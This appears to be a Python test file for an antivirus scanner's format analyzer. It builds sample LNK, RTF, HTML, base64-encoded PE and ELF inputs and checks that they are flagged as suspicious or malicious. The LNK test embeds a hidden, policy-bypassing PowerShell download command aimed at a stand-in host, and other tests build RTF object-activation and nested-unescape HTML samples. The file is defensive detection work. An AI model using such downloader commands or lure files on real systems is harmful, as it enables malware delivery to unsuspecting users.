"""非 PE 结构化格式链（LNK/RTF/HTML/OLE/Base64-PE）的回归测试。"""

from __future__ import annotations

import base64
import struct

from dreamav.scan.formats import analyze, find_embedded_pe


def _minimal_pe() -> bytes:
    """构造一个只满足 PE 头/节表合法性检查的最小 PE（不要求可执行）。"""
    buf = bytearray(0x400)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x80)
    pe = 0x80
    buf[pe:pe + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe + 4, 0x14C, 1, 0, 0, 0, 0xE0, 0x0102)
    struct.pack_into("<H", buf, pe + 24, 0x10B)
    # 一个节表项（只要求能放下）
    sec = pe + 24 + 0xE0
    buf[sec:sec + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIII", buf, sec + 8, 0x1000, 0x1000, 0x200, 0x200)
    return bytes(buf)


def test_lnk_hidden_powershell_download_is_malicious():
    command = (
        "powershell.exe -w hidden -nop -noni -exec bypass -c "
        "$w=New-Object Net.WebClient;"
        "$w.DownloadString('https://example.invalid/a.txt')"
    )
    data = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64 + command.encode("utf-16-le")
    finding = analyze(data, "invoice.lnk")
    assert finding is not None
    assert finding.kind == "lnk"
    assert finding.verdict == "malicious"


def test_normal_app_lnk_is_not_flagged():
    data = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64 + (
        r"C:\Program Files\Vendor\app.exe --startup"
    ).encode("utf-16-le")
    assert analyze(data, "app.lnk") is None


def test_rtf_object_activation_is_suspicious():
    data = (
        b"{\\rtf1\\ansi{\\object\\objemb{\\*\\objclass Equation.3}"
        b"{\\*\\objdata 0105000002000000}{\\objupdate}}}"
    )
    finding = analyze(data, "invoice.rtf")
    assert finding is not None
    assert finding.kind == "rtf"
    assert finding.verdict in ("suspicious", "malicious")


def test_html_unescape_chain_is_suspicious():
    data = (
        b'<html><script>document.write(unescape("%3Cscript%3E'
        b'document.write(unescape(%25253Cscript%25253E))%3C/script%3E"))</script></html>'
    )
    finding = analyze(data, "invoice.html")
    assert finding is not None
    assert finding.kind == "html"
    assert finding.verdict == "suspicious"


def test_base64_encoded_pe_is_malicious():
    payload = base64.b64encode(_minimal_pe())
    data = b"const payload = '" + payload + b"';\n"
    finding = analyze(data, "loader.txt")
    assert finding is not None
    assert finding.kind == "base64"
    assert finding.verdict == "malicious"


def test_find_embedded_pe_after_zero_padding():
    pe = _minimal_pe()
    data = b"\x00" * 0x1000 + pe
    assert find_embedded_pe(data) == 0x1000


def test_plain_text_is_not_a_format_hit():
    assert analyze(b"hello world\n" * 100, "readme.txt") is None


def _elf_header(*, bits: int = 32, e_type: int = 2, machine: int = 40,
                shoff: int = 0, shnum: int = 0) -> bytes:
    buf = bytearray(0x100)
    buf[0:4] = b"\x7fELF"
    buf[4] = 1 if bits == 32 else 2
    buf[5] = 1  # little endian
    buf[6] = 1
    struct.pack_into("<HH", buf, 16, e_type, machine)
    if bits == 32:
        struct.pack_into("<I", buf, 0x20, shoff)
        struct.pack_into("<H", buf, 0x30, shnum)
    else:
        struct.pack_into("<Q", buf, 0x28, shoff)
        struct.pack_into("<H", buf, 0x3C, shnum)
    return bytes(buf)


def test_iot_arch_elf_executable_is_malicious():
    finding = analyze(_elf_header(bits=32, machine=40), "drop.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "malicious"


def test_stripped_x86_elf_executable_is_suspicious():
    finding = analyze(_elf_header(bits=32, machine=3, shoff=0, shnum=0), "drop.bin")
    assert finding is not None
    assert finding.kind == "elf"
    assert finding.verdict == "suspicious"


def test_elf_shared_library_is_not_flagged():
    finding = analyze(_elf_header(bits=64, machine=40, e_type=3), "libfoo.so")
    assert finding is None
